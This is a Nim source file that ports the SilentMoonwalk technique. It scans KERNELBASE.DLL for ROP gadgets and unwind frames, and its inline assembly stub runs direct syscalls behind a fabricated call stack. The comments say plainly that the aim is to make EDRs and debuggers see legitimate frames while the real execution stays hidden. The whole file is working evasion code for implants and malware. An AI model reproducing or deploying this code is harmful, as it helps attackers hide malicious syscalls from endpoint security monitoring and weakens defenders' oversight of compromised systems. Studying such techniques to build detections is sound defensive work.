## SilentMoonwalk Implementation - ROP Gadget-based Call Stack Spoofing
## Port of https://github.com/klezVirus/SilentMoonwalk
##
## This technique uses ROP gadgets to desynchronize real execution flow from
## the call stack unwinding path that EDRs and debuggers follow.
##
## ONE-TIME SETUP, 0ms runtime overhead per syscall

# Imports are OUTSIDE the when block so they're available at module scope
import winim/lean
import strformat
import strutils

when USE_STACK_SPOOF:
  # ============================================================================
  # Type Definitions
  # ============================================================================

  type
    IMAGE_RUNTIME_FUNCTION_ENTRY* {.bycopy, packed.} = object
      BeginAddress*: DWORD
      EndAddress*: DWORD
      UnwindData*: DWORD

    UNWIND_CODE* {.bycopy, packed.} = object
      codeOffset*: uint8
      unwindOpAndOpInfo*: uint8

    UNWIND_INFO* {.bycopy, packed.} = object
      versionAndFlags*: uint8
      sizeOfProlog*: uint8
      countOfCodes*: uint8
      frameRegisterAndOffset*: uint8
      unwindCode*: UncheckedArray[UNWIND_CODE]

    UNWIND_CODE_OPS* = enum
      UWOP_PUSH_NONVOL = 0
      UWOP_ALLOC_LARGE = 1
      UWOP_ALLOC_SMALL = 2
      UWOP_SET_FPREG = 3
      UWOP_SAVE_NONVOL = 4
      UWOP_SAVE_NONVOL_FAR = 5
      UWOP_SAVE_XMM128 = 8
      UWOP_SAVE_XMM128_FAR = 9
      UWOP_PUSH_MACHFRAME = 10

    GadgetInfo* = object
      functionPointer*: pointer      # Address of function to use in fake frame
      stackSize*: uint64              # Total stack frame size
      gadgetAddress*: pointer         # For JMP/ADD gadgets only
      frameOffset*: uint64            # Offset where RBP is pushed (for UWOP_PUSH_NONVOL)
      targetOffset*: uint64           # Random offset within function for diversity

    SPOOFER* = object
      # Kernel addresses
      kernelBaseAddress*: pointer
      kernelBaseAddressEnd*: pointer

      # Thread start addresses (required for full call stack)
      rtlUserThreadStartAddress*: pointer
      baseThreadInitThunkAddress*: pointer

      # Frame pointers (two legitimate frames from KERNELBASE.DLL)
      firstFrameFunctionPointer*: pointer
      secondFrameFunctionPointer*: pointer

      # ROP gadgets for desynchronization
      jmpRbxGadget*: pointer          # JMP [RBX] - desync real execution from unwinding
      addRspXGadget*: pointer         # ADD RSP, X - stack pivot gadget

      # Stack frame sizes
      firstFrameSize*: uint64
      firstFrameRandomOffset*: uint64
      secondFrameSize*: uint64
      secondFrameRandomOffset*: uint64

      jmpRbxGadgetFrameSize*: uint64
      addRspXGadgetFrameSize*: uint64

      # Thread start frame sizes
      rtlUserThreadStartFrameSize*: uint64
      baseThreadInitThunkFrameSize*: uint64

      # Frame metadata
      stackOffsetWhereRbpIsPushed*: uint64  # For UWOP_PUSH_NONVOL frame

      # Others
      jmpRbxGadgetRef*: pointer       # Reference to JMP [RBX] gadget address
      spoofFunctionPointer*: pointer
      returnAddress*: pointer

      # Function arguments (up to 8)
      nargs*: uint64
      arg01*: pointer
      arg02*: pointer
      arg03*: pointer
      arg04*: pointer
      arg05*: pointer
      arg06*: pointer
      arg07*: pointer
      arg08*: pointer

      # Syscall number (for NT syscalls, set EAX before syscall instruction)
      ssn*: DWORD
      ssnPad*: DWORD  # Padding for alignment

  # Global SPOOFER configuration (initialized once)
  var g_spoofer*: SPOOFER

  # ============================================================================
  # Constants
  # ============================================================================

  const
    JMP_RBX_PATTERN* = 0x23FF'u16      # 0xFF 0x23 (JMP [RBX])
    ADD_RSP_PATTERN* = 0xC48348'u32    # 0x48 0x83 0xC4 XX (ADD RSP, X)
    RET_OPCODE* = 0xC3'u8              # RET instruction

    RBP_OP_INFO* = 0x5                  # OpInfo for RBP in UWOP_PUSH_NONVOL

  # ============================================================================
  # Helper Functions
  # ============================================================================

  proc getUnwindOp(code: UNWIND_CODE): uint8 {.inline.} =
    ## Extract UnwindOp from packed byte
    return code.unwindOpAndOpInfo and 0x0F

  proc getOpInfo(code: UNWIND_CODE): uint8 {.inline.} =
    ## Extract OpInfo from packed byte
    return (code.unwindOpAndOpInfo shr 4) and 0x0F

  proc getVersion(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract version from packed byte
    return info.versionAndFlags and 0x07

  proc getFlags(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract flags from packed byte
    return (info.versionAndFlags shr 3) and 0x1F

  proc getFrameRegister(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract frame register from packed byte
    return info.frameRegisterAndOffset and 0x0F

  proc getFrameOffset(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract frame offset from packed byte
    return (info.frameRegisterAndOffset shr 4) and 0x0F

  when defined(STACK_SPOOF_DEBUG):
    proc dumpUnwindCode(code: UNWIND_CODE) =
      echo &"  CodeOffset: 0x{code.codeOffset:02X}, UnwindOp: {getUnwindOp(code)}, OpInfo: {getOpInfo(code)}"

  # ============================================================================
  # Runtime Function Table Access
  # ============================================================================

  proc getRuntimeFunctionTable(moduleBase: pointer, count: var uint32): ptr UncheckedArray[IMAGE_RUNTIME_FUNCTION_ENTRY] =
    ## Get the Runtime Function Table (.pdata section) from a module
    let dosHeader = cast[PIMAGE_DOS_HEADER](moduleBase)
    if dosHeader.e_magic != IMAGE_DOS_SIGNATURE:
      return nil

    let ntHeaders = cast[PIMAGE_NT_HEADERS](cast[ByteAddress](moduleBase) + dosHeader.e_lfanew)
    if ntHeaders.Signature != IMAGE_NT_SIGNATURE:
      return nil

    let exceptionDir = ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION]
    if exceptionDir.Size == 0:
      return nil

    count = uint32(exceptionDir.Size) div uint32(sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY))
    result = cast[ptr UncheckedArray[IMAGE_RUNTIME_FUNCTION_ENTRY]](
      cast[ByteAddress](moduleBase) + exceptionDir.VirtualAddress
    )

  proc getUnwindInfo(moduleBase: pointer, rtFunc: IMAGE_RUNTIME_FUNCTION_ENTRY): ptr UNWIND_INFO =
    ## Get UNWIND_INFO structure for a runtime function
    result = cast[ptr UNWIND_INFO](
      cast[ByteAddress](moduleBase) + rtFunc.UnwindData
    )

  # ============================================================================
  # Stack Frame Size Calculation
  # ============================================================================

  proc calculateStackFrameSize(moduleBase: pointer, rtFunc: IMAGE_RUNTIME_FUNCTION_ENTRY): uint64 =
    ## Calculate total stack frame size by parsing UNWIND_INFO codes
    ## Port of GetStackFrameSize from SilentMoonwalk

    let unwindInfo = getUnwindInfo(moduleBase, rtFunc)
    if unwindInfo == nil:
      return 0

    var totalSize: uint64 = 0
    var i: int = 0

    while i < unwindInfo.countOfCodes.int:
      let code = unwindInfo.unwindCode[i]
      let op = getUnwindOp(code)
      let opInfo = getOpInfo(code)

      case op:
      of UWOP_PUSH_NONVOL.uint8:
        # Each push = 8 bytes
        totalSize += 8
        i += 1

      of UWOP_ALLOC_LARGE.uint8:
        if opInfo == 0:
          # Next slot contains allocation size / 8
          i += 1
          if i < unwindInfo.countOfCodes.int:
            totalSize += uint64(unwindInfo.unwindCode[i].codeOffset) * 8
        else:
          # Next two slots contain allocation size
          i += 1
          if i + 1 < unwindInfo.countOfCodes.int:
            let low = uint64(unwindInfo.unwindCode[i].codeOffset)
            let high = uint64(unwindInfo.unwindCode[i + 1].codeOffset)
            totalSize += (high shl 16) or low
          i += 1
        i += 1

      of UWOP_ALLOC_SMALL.uint8:
        # OpInfo * 8 + 8
        totalSize += uint64(opInfo) * 8 + 8
        i += 1

      of UWOP_SET_FPREG.uint8:
        # No stack allocation, just sets frame pointer
        i += 1

      of UWOP_SAVE_NONVOL.uint8, UWOP_SAVE_XMM128.uint8:
        # Skip the offset slot
        i += 2

      of UWOP_SAVE_NONVOL_FAR.uint8, UWOP_SAVE_XMM128_FAR.uint8:
        # Skip the two offset slots
        i += 3

      of UWOP_PUSH_MACHFRAME.uint8:
        if opInfo == 0:
          totalSize += 40
        else:
          totalSize += 48
        i += 1

      else:
        # Unknown opcode, skip
        i += 1

    return totalSize

  # ============================================================================
  # Gadget Discovery Functions
  # ============================================================================

  proc findPrologGadget*(moduleBase: pointer): GadgetInfo =
    ## Find a function with UWOP_SET_FPREG (sets frame pointer)
    ## This creates a legitimate-looking frame that EDRs trust
    ## Port of FindProlog from SilentMoonwalk (line 211)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for UWOP_SET_FPREG gadget..."

    var skip: uint32 = 0

    for i in 0..<rtCount:
      if skip > 0:
        skip -= 1
        continue

      let rtFunc = rtTable[i]
      let unwindInfo = getUnwindInfo(moduleBase, rtFunc)
      if unwindInfo == nil:
        continue

      # Look for UWOP_SET_FPREG in unwind codes
      var foundSetFpreg = false
      for j in 0..<unwindInfo.countOfCodes.int:
        let code = unwindInfo.unwindCode[j]
        if getUnwindOp(code) == UWOP_SET_FPREG.uint8:
          foundSetFpreg = true
          break

      if not foundSetFpreg:
        continue

      # Calculate stack frame size
      let frameSize = calculateStackFrameSize(moduleBase, rtFunc)
      if frameSize == 0 or frameSize > 0x500:
        continue

      # Found a suitable gadget!
      let funcAddr = cast[pointer](cast[ByteAddress](moduleBase) + rtFunc.BeginAddress)

      when defined(STACK_SPOOF_DEBUG):
        echo &"[+] Found UWOP_SET_FPREG gadget at offset 0x{rtFunc.BeginAddress:08X}, frame size: 0x{frameSize:X}"

      result.functionPointer = funcAddr
      result.stackSize = frameSize
      result.targetOffset = 0  # Can randomize later
      return

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No suitable UWOP_SET_FPREG gadget found"

  proc findPushRbpGadget*(moduleBase: pointer): GadgetInfo =
    ## Find a function with UWOP_PUSH_NONVOL for RBP
    ## This creates the second legitimate frame
    ## Port of FindPushRbp from SilentMoonwalk (line 249)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for UWOP_PUSH_NONVOL(RBP) gadget..."

    var skip: uint32 = 0

    for i in 0..<rtCount:
      if skip > 0:
        skip -= 1
        continue

      let rtFunc = rtTable[i]
      let unwindInfo = getUnwindInfo(moduleBase, rtFunc)
      if unwindInfo == nil:
        continue

      # Look for UWOP_PUSH_NONVOL with RBP (OpInfo = 5)
      var foundPushRbp = false
      var rbpPushIndex: int = -1

      for j in 0..<unwindInfo.countOfCodes.int:
        let code = unwindInfo.unwindCode[j]
        if getUnwindOp(code) == UWOP_PUSH_NONVOL.uint8 and getOpInfo(code) == RBP_OP_INFO:
          foundPushRbp = true
          rbpPushIndex = j
          break

      if not foundPushRbp:
        continue

      # Calculate stack frame size
      let frameSize = calculateStackFrameSize(moduleBase, rtFunc)
      if frameSize == 0 or frameSize > 0x500:
        continue

      # Calculate offset where RBP is pushed
      var offsetWhereRbpIsPushed: uint64 = 0
      for j in 0..<rbpPushIndex:
        let code = unwindInfo.unwindCode[j]
        let op = getUnwindOp(code)

        case op:
        of UWOP_PUSH_NONVOL.uint8:
          offsetWhereRbpIsPushed += 8
        of UWOP_ALLOC_SMALL.uint8:
          offsetWhereRbpIsPushed += uint64(getOpInfo(code)) * 8 + 8
        else:
          discard

      # Found a suitable gadget!
      let funcAddr = cast[pointer](cast[ByteAddress](moduleBase) + rtFunc.BeginAddress)

      when defined(STACK_SPOOF_DEBUG):
        echo &"[+] Found UWOP_PUSH_NONVOL(RBP) gadget at offset 0x{rtFunc.BeginAddress:08X}, frame size: 0x{frameSize:X}, RBP offset: 0x{offsetWhereRbpIsPushed:X}"

      result.functionPointer = funcAddr
      result.stackSize = frameSize
      result.frameOffset = offsetWhereRbpIsPushed
      result.targetOffset = 0  # Can randomize later
      return

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No suitable UWOP_PUSH_NONVOL(RBP) gadget found"

  proc findJmpRbxGadget*(moduleBase: pointer): GadgetInfo =
    ## Find JMP [RBX] gadget - the KEY desynchronization gadget
    ## This causes real execution to jump while unwinding follows fake path
    ## Port of FindGadget (JMP_RBX) from SilentMoonwalk (line 290)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for JMP [RBX] gadget (0xFF 0x23)..."

    for i in 0..<rtCount:
      let rtFunc = rtTable[i]
      let funcStart = cast[ByteAddress](moduleBase) + rtFunc.BeginAddress
      let funcEnd = cast[ByteAddress](moduleBase) + rtFunc.EndAddress

      # Search for JMP [RBX] pattern: 0xFF 0x23
      var currentAddr = funcStart
      while currentAddr < funcEnd - 1:
        let pattern = cast[ptr uint16](currentAddr)[]
        if pattern == JMP_RBX_PATTERN:
          # Found it! Now get its frame size
          let frameSize = calculateStackFrameSize(moduleBase, rtFunc)

          when defined(STACK_SPOOF_DEBUG):
            echo &"[+] Found JMP [RBX] gadget at offset 0x{currentAddr - cast[ByteAddress](moduleBase):08X}, frame size: 0x{frameSize:X}"

          result.gadgetAddress = cast[pointer](currentAddr)
          result.functionPointer = cast[pointer](funcStart)
          result.stackSize = frameSize
          return
        currentAddr += 1

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No JMP [RBX] gadget found"

  proc findStackPivotGadget*(moduleBase: pointer): GadgetInfo =
    ## Find ADD RSP, X gadget for stack pivoting
    ## This is used to adjust stack pointer during spoofing
    ## Port of FindGadget (ADD_RSP_X) from SilentMoonwalk (line 290)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for ADD RSP, X gadget (0x48 0x83 0xC4 XX)..."

    for i in 0..<rtCount:
      let rtFunc = rtTable[i]
      let funcStart = cast[ByteAddress](moduleBase) + rtFunc.BeginAddress
      let funcEnd = cast[ByteAddress](moduleBase) + rtFunc.EndAddress

      # Search for ADD RSP pattern: 0x48 0x83 0xC4 XX followed by RET (0xC3)
      # The ROP chain REQUIRES a RET after ADD RSP to pop our planted JmpRbxGadget
      var currentAddr = funcStart
      while currentAddr < funcEnd - 4:  # Need 5 bytes: 4 for ADD RSP + 1 for RET
        let b1 = cast[ptr uint8](currentAddr)[]
        let b2 = cast[ptr uint8](currentAddr + 1)[]
        let b3 = cast[ptr uint8](currentAddr + 2)[]

        if b1 == 0x48 and b2 == 0x83 and b3 == 0xC4:
          # Found ADD RSP, X pattern - now check for RET
          let addValue = cast[ptr uint8](currentAddr + 3)[]
          let nextByte = cast[ptr uint8](currentAddr + 4)[]

          # CRITICAL: Must have RET (0xC3) after ADD RSP for ROP chain to work
          if nextByte != 0xC3:
            currentAddr += 1
            continue

          # Prefer larger stack pivots (>= 0x38 for our plant offset)
          # We need addValue >= 0x38 because we plant JmpRbxGadget at [RSP+addValue]
          if addValue >= 0x38:
            when defined(STACK_SPOOF_DEBUG):
              echo &"[+] Found ADD RSP, 0x{addValue:02X}; RET gadget at offset 0x{currentAddr - cast[ByteAddress](moduleBase):08X}"

            result.gadgetAddress = cast[pointer](currentAddr)
            result.functionPointer = cast[pointer](funcStart)
            # Store the actual ADD value, not frame size - this is what we need for ROP
            result.stackSize = uint64(addValue)
            return
        currentAddr += 1

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No suitable ADD RSP gadget found"

  # ============================================================================
  # Initialization
  # ============================================================================

  proc initStackMoonwalk*(): bool =
    ## Initialize SilentMoonwalk by discovering all required gadgets
    ## This is called ONCE at program startup
    ## Returns true if all gadgets were found successfully

    when defined(STACK_SPOOF_DEBUG):
      echo "\n[*] Initializing SilentMoonwalk call stack spoofing..."

    # Get KERNELBASE.DLL base address
    let kernelBase = GetModuleHandleA("kernelbase.dll")
    if kernelBase == 0:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get KERNELBASE.DLL handle"
      return false

    g_spoofer.kernelBaseAddress = cast[pointer](kernelBase)

    when defined(STACK_SPOOF_DEBUG):
      echo &"[+] KERNELBASE.DLL base: 0x{cast[ByteAddress](kernelBase):016X}"

    # Find first frame: UWOP_SET_FPREG gadget
    let firstFrame = findPrologGadget(g_spoofer.kernelBaseAddress)
    if firstFrame.functionPointer == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find first frame (UWOP_SET_FPREG)"
      return false

    g_spoofer.firstFrameFunctionPointer = firstFrame.functionPointer
    g_spoofer.firstFrameSize = firstFrame.stackSize
    g_spoofer.firstFrameRandomOffset = 0  # TODO: Randomize

    # Find second frame: UWOP_PUSH_NONVOL(RBP) gadget
    let secondFrame = findPushRbpGadget(g_spoofer.kernelBaseAddress)
    if secondFrame.functionPointer == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find second frame (UWOP_PUSH_NONVOL RBP)"
      return false

    g_spoofer.secondFrameFunctionPointer = secondFrame.functionPointer
    g_spoofer.secondFrameSize = secondFrame.stackSize
    g_spoofer.stackOffsetWhereRbpIsPushed = secondFrame.frameOffset
    g_spoofer.secondFrameRandomOffset = 0  # TODO: Randomize

    # Find JMP [RBX] desync gadget - THE KEY COMPONENT
    let jmpGadget = findJmpRbxGadget(g_spoofer.kernelBaseAddress)
    if jmpGadget.gadgetAddress == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find JMP [RBX] gadget (critical!)"
      return false

    g_spoofer.jmpRbxGadget = jmpGadget.gadgetAddress
    g_spoofer.jmpRbxGadgetFrameSize = jmpGadget.stackSize

    # Find ADD RSP, X stack pivot gadget
    let stackPivot = findStackPivotGadget(g_spoofer.kernelBaseAddress)
    if stackPivot.gadgetAddress == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find ADD RSP gadget"
      return false

    g_spoofer.addRspXGadget = stackPivot.gadgetAddress
    g_spoofer.addRspXGadgetFrameSize = stackPivot.stackSize

    when defined(STACK_SPOOF_DEBUG):
      echo "\n[+] SilentMoonwalk initialization complete!"
      echo &"    First frame:  0x{cast[ByteAddress](g_spoofer.firstFrameFunctionPointer):016X} (size: 0x{g_spoofer.firstFrameSize:X})"
      echo &"    Second frame: 0x{cast[ByteAddress](g_spoofer.secondFrameFunctionPointer):016X} (size: 0x{g_spoofer.secondFrameSize:X}, RBP@0x{g_spoofer.stackOffsetWhereRbpIsPushed:X})"
      echo &"    JMP [RBX]:    0x{cast[ByteAddress](g_spoofer.jmpRbxGadget):016X} (size: 0x{g_spoofer.jmpRbxGadgetFrameSize:X})"
      echo &"    ADD RSP:      0x{cast[ByteAddress](g_spoofer.addRspXGadget):016X} (size: 0x{g_spoofer.addRspXGadgetFrameSize:X})"

    return true

  # ============================================================================
  # Spoofed Call Wrapper - ASM Stub Implementation
  # ============================================================================

  ## This is the critical stack manipulation code that performs the actual spoofing
  ## Port of DesyncSpoofer.asm from SilentMoonwalk
  ##
  ## How it works:
  ## 1. RBP tracks the REAL stack (original control flow)
  ## 2. RSP is manipulated to create FAKE frames for unwinding
  ## 3. JMP [RBX] gadget causes real execution to jump while unwinding follows fake path
  ## 4. Result: EDR/debugger sees legitimate call stack, real code executes normally

  proc spoofCall*(config: ptr SPOOFER): uint64 {.asmNoStackFrame.} =
    ## Execute a syscall with spoofed call stack using SilentMoonwalk ROP chain
    ## This is the CORE of SilentMoonwalk - all stack magic happens here
    ##
    ## Stack layout during execution:
    ##   [RBP] -> Real stack (original control flow)
    ##   [RSP] -> Fake stack (unwinding path for EDR)
    ##
    ## ROP Chain Flow:
    ##   1. JMP to syscall instruction (EAX=SSN, R10=arg1)
    ##   2. syscall executes, then RET pops AddRspXGadget address
    ##   3. ADD RSP, X adjusts stack, RET pops JmpRbxGadget address
    ##   4. JMP [RBX] dereferences RBX (points to restore addr), jumps to restore
    ##   5. Restore: RSP=RBP, restore regs, RET to original caller
    ##
    ## When EDR unwinds: sees fake KERNELBASE.DLL frames, looks legitimate
    ## Real execution: flows through ROP chain back to our restore proc
    ##
    ## Port of DesyncSpoofer.asm from klezVirus/SilentMoonwalk
    ## SPOOFER struct offsets:
    ##   32: firstFrameFunctionPointer    48: jmpRbxGadget
    ##   40: secondFrameFunctionPointer   56: addRspXGadget
    ##   64: firstFrameSize               72: firstFrameRandomOffset
    ##   80: secondFrameSize              88: secondFrameRandomOffset
    ##   96: jmpRbxGadgetFrameSize       104: addRspXGadgetFrameSize
    ##  128: stackOffsetWhereRbpIsPushed 136: jmpRbxGadgetRef
    ##  144: spoofFunctionPointer        152: returnAddress
    ##  168-224: arg01-arg08             232: ssn (DWORD)

    asm """
      .intel_syntax noprefix

      # ===== PROLOG: Save non-volatile registers in shadow space =====
      mov     [rsp+0x08], rbp
      mov     [rsp+0x10], rbx
      mov     [rsp+0x18], r12
      mov     [rsp+0x20], r13

      # Save SPOOFER pointer (RCX on entry per Windows x64 ABI)
      mov     r12, rcx

      # ===== Create JmpRbxGadgetRef: pointer to JmpRbxGadget on stack =====
      # Store JmpRbxGadget at RSP+0x28, then save address of that location
      mov     rbx, [r12+48]           # rbx = jmpRbxGadget
      mov     [rsp+0x28], rbx         # store gadget at shadow+28h
      lea     rbx, [rsp+0x28]         # rbx = address of stored gadget
      mov     [r12+136], rbx          # jmpRbxGadgetRef = &stack[28h]

      # ===== Save original stack pointer in RBP =====
      mov     rbp, rsp

      # ===== Push restore label address =====
      # After all ROP gadgets execute, JMP [RBX] will land here
      lea     rax, [rip + .Lrestore]
      push    rax

      # RBX now points to restore address on stack (for JMP [RBX] gadget)
      lea     rbx, [rsp]

      # ===== FIRST FAKE FRAME: UWOP_SET_FPREG function =====
      # Push function pointer + random offset (looks like return address)
      mov     rax, [r12+32]           # firstFrameFunctionPointer
      add     rax, [r12+72]           # + firstFrameRandomOffset
      push    rax

      # Allocate space for second frame and plant fake RBP
      mov     rax, [r12+80]           # secondFrameSize
      sub     rsp, rax

      # Plant fake saved RBP at proper offset
      # This makes stack unwinding find a "valid" frame chain
      mov     rax, [r12+152]          # returnAddress
      sub     rax, [r12+64]           # - firstFrameSize
      mov     r10, [r12+128]          # stackOffsetWhereRbpIsPushed
      mov     [rsp+r10], rax          # plant fake RBP

      # ===== SECOND FAKE FRAME: UWOP_PUSH_NONVOL(RBP) function =====
      mov     rax, [r12+40]           # secondFrameFunctionPointer
      add     rax, [r12+88]           # + secondFrameRandomOffset
      push    rax

      # ===== JMP [RBX] GADGET FRAME =====
      # Allocate frame size for JMP [RBX] gadget
      sub     rsp, [r12+96]           # jmpRbxGadgetFrameSize

      # Push pointer to restore address (JmpRbxGadgetRef)
      # JMP [RBX] will dereference this to find restore proc
      mov     rax, [r12+136]          # jmpRbxGadgetRef (points to restore)
      push    rax

      # ===== ADD RSP, X GADGET FRAME (Stack Pivot) =====
      # Allocate frame size for ADD RSP gadget (now stores actual ADD value)
      mov     r11, [r12+104]          # addRspXGadgetFrameSize = ADD RSP value
      sub     rsp, r11

      # Plant JmpRbxGadget at offset = addRspValue
      # After SUB RSP,X + PUSH + syscall;ret + ADD RSP,X:
      #   RSP ends up at (current RSP + X), so we plant at [RSP + X]
      mov     r10, [r12+48]           # jmpRbxGadget
      mov     [rsp+r11], r10          # plant at dynamic offset

      # Push AddRspXGadget address - THIS IS WHAT syscall;ret RETURNS TO
      push    qword ptr [r12+56]      # addRspXGadget

      # Store frame size reference at RBP+0x28 (for debugging/tracking)
      mov     rax, [r12+104]          # addRspXGadgetFrameSize
      mov     [rbp+0x28], rax

      # ===== SET UP STACK ARGUMENTS (args 5-8) =====
      # Syscalls with >4 args expect args 5+ at [RSP+0x28], [RSP+0x30], etc.
      # These offsets are: arg05=200, arg06=208, arg07=216, arg08=224
      mov     rax, [r12+200]          # arg05
      mov     [rsp+0x28], rax
      mov     rax, [r12+208]          # arg06
      mov     [rsp+0x30], rax
      mov     rax, [r12+216]          # arg07
      mov     [rsp+0x38], rax
      mov     rax, [r12+224]          # arg08
      mov     [rsp+0x40], rax

      # ===== SET UP REGISTER ARGUMENTS (args 1-4) =====
      # Note: We do NOT allocate shadow space here because:
      # 1. syscall doesn't need usermode shadow space (kernel transition)
      # 2. More importantly, syscall;ret's RET must pop AddRspXGadget from stack
      #    If we sub rsp, the ret would pop garbage instead of our ROP chain
      mov     r9, [r12+192]           # arg04 -> R9
      mov     r8, [r12+184]           # arg03 -> R8
      mov     rdx, [r12+176]          # arg02 -> RDX

      # Save SSN before loading arg01 (which clobbers r12 access via rcx)
      mov     r13d, [r12+232]         # Save SSN in R13D

      # Load arg01 into RCX
      mov     rcx, [r12+168]          # arg01 -> RCX

      # ===== SET UP SYSCALL REGISTERS =====
      mov     r10, rcx                # R10 = arg1 (syscall convention)
      mov     eax, r13d               # EAX = SSN

      # Get target address into r13 for the jump
      mov     r13, [r12+144]          # spoofFunctionPointer

      # ===== EXECUTE: JMP to syscall instruction =====
      # Stack state: [RSP] = AddRspXGadget address
      # After syscall;ret: RET pops AddRspXGadget -> ROP chain begins:
      #   ADD RSP,X -> RET -> pops JmpRbxGadget -> JMP [RBX] -> Restore
      jmp     r13

      # ===== RESTORE PROCEDURE =====
      # JMP [RBX] eventually lands here after ROP chain completes
    .Lrestore:
      # RAX contains syscall return value - preserve it

      # Restore original stack pointer (undoes all fake frame manipulation)
      mov     rsp, rbp

      # Restore non-volatile registers from shadow space
      mov     rbp, [rsp+0x08]
      mov     rbx, [rsp+0x10]
      mov     r12, [rsp+0x18]
      mov     r13, [rsp+0x20]

      # Return to original caller
      ret

      .att_syntax prefix
    """

  # ============================================================================
  # High-Level Syscall Wrapper
  # ============================================================================

  proc callSpoofed*(ssn: DWORD, funcAddr: pointer, arg1: uint64 = 0, arg2: uint64 = 0, arg3: uint64 = 0, arg4: uint64 = 0,
                    arg5: uint64 = 0, arg6: uint64 = 0, arg7: uint64 = 0, arg8: uint64 = 0): uint64 =
    ## High-level wrapper to call a syscall with spoofed stack (supports up to 8 arguments)
    ## Usage: callSpoofed(ssn, syscallAddr, handle, baseAddr, buffer, size)

    # Count actual arguments
    var argCount: uint64 = 0
    if arg1 != 0 or arg2 != 0 or arg3 != 0 or arg4 != 0: argCount = 4
    if arg5 != 0: argCount = 5
    if arg6 != 0: argCount = 6
    if arg7 != 0: argCount = 7
    if arg8 != 0: argCount = 8

    # Configure SPOOFER for this call
    g_spoofer.spoofFunctionPointer = funcAddr
    g_spoofer.returnAddress = nil  # TODO: Calculate proper return address
    g_spoofer.ssn = ssn           # Syscall number for EAX
    g_spoofer.nargs = argCount
    g_spoofer.arg01 = cast[pointer](arg1)
    g_spoofer.arg02 = cast[pointer](arg2)
    g_spoofer.arg03 = cast[pointer](arg3)
    g_spoofer.arg04 = cast[pointer](arg4)
    g_spoofer.arg05 = cast[pointer](arg5)
    g_spoofer.arg06 = cast[pointer](arg6)
    g_spoofer.arg07 = cast[pointer](arg7)
    g_spoofer.arg08 = cast[pointer](arg8)

    # Execute with spoofed stack!
    result = spoofCall(addr g_spoofer)
